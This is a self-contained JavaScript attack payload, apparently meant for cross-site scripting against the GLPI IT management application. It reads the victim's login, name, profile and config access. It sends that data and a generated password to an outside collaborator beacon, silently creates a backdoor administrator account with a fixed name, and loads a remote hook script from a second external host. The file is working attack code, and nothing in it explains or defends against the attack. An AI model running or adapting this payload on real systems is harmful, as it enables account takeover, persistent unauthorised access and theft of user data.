(function () {
  'use strict';

  const BEACON = 'https://b4gqno3barkghqqb8x6ncf2cs3yumlaa.collaborator.intrinsec.io';
  const ORIGIN = location.origin;

  async function getContext() {
    const ctx = { origin: ORIGIN };

    try {
      if (typeof CFG_GLPI === 'object' && CFG_GLPI) {
        ctx.glpi_version = CFG_GLPI.version || null;
        ctx.cfg_url      = CFG_GLPI.root_doc || null;
      }
    } catch (e) {}

    try {
      const u = document.querySelector('.user-menu, #c_recherche, [class*="navbar"] .username');
      if (u) ctx.header_text = u.textContent.trim().replace(/\s+/g, ' ').slice(0, 200);
    } catch (e) {}

    try {
      const html = await (await fetch(ORIGIN + '/front/preference.php', { credentials: 'include' })).text();
      const doc  = new DOMParser().parseFromString(html, 'text/html');

      const login = doc.querySelector('input[name="name"]');
      if (login) ctx.login = login.value;

      const real = doc.querySelector('input[name="realname"]');
      if (real) ctx.realname = real.value;

      const prof = doc.querySelector('.profile-selector .selected, [name="profiles_id"] option[selected]');
      if (prof) ctx.active_profile = prof.textContent.trim();

      ctx.has_config_access = !!doc.querySelector('a[href*="config.form.php"], a[href*="/front/setup"]');
    } catch (e) { ctx.pref_error = String(e); }

    try {
      const r = await fetch(ORIGIN + '/front/config.form.php', { credentials: 'include', redirect: 'manual' });
      ctx.config_status = r.status;
    } catch (e) {}

    return ctx;
  }

  function report(stage, extra) {
    const payload = JSON.stringify({ stage, url: location.href, t: Date.now(), ...extra });
    try { navigator.sendBeacon(BEACON, payload); }
    catch (e) { new Image().src = BEACON + '?s=' + encodeURIComponent(stage); }
  }

  async function getFreshToken(formUrl) {
    const html  = await (await fetch(formUrl, { credentials: 'include' })).text();
    const doc   = new DOMParser().parseFromString(html, 'text/html');
    const input = doc.querySelector('input[name="_glpi_csrf_token"]');
    return input ? input.value : null;
  }

  async function createAdmin(ctx) {
    const pass = 'AB$' + Math.random().toString(36).slice(2, 10);
    const res = await fetch('/front/user.form.php',{method:'POST',body:new URLSearchParams({add:1,name:'fbs_isc',password:pass,password2:pass,_profiles_id:4,_glpi_csrf_token:document.querySelector('[name=_glpi_csrf_token]').value})})
    report('done', { ctx, http: res.status, created: 'fbs_isc', pass });
  }

  (async () => {
    const ctx = await getContext();
    report('fired', { ctx });
    await createAdmin(ctx);
    try { window.__glpi_ctx = ctx; } catch (e) {}
    const s = document.createElement('script');
    s.src = 'https://doom.intrinsec.com/hook.js';
    (document.head || document.documentElement).appendChild(s);
  })().catch(e => report('error', { msg: String(e) }));
})();
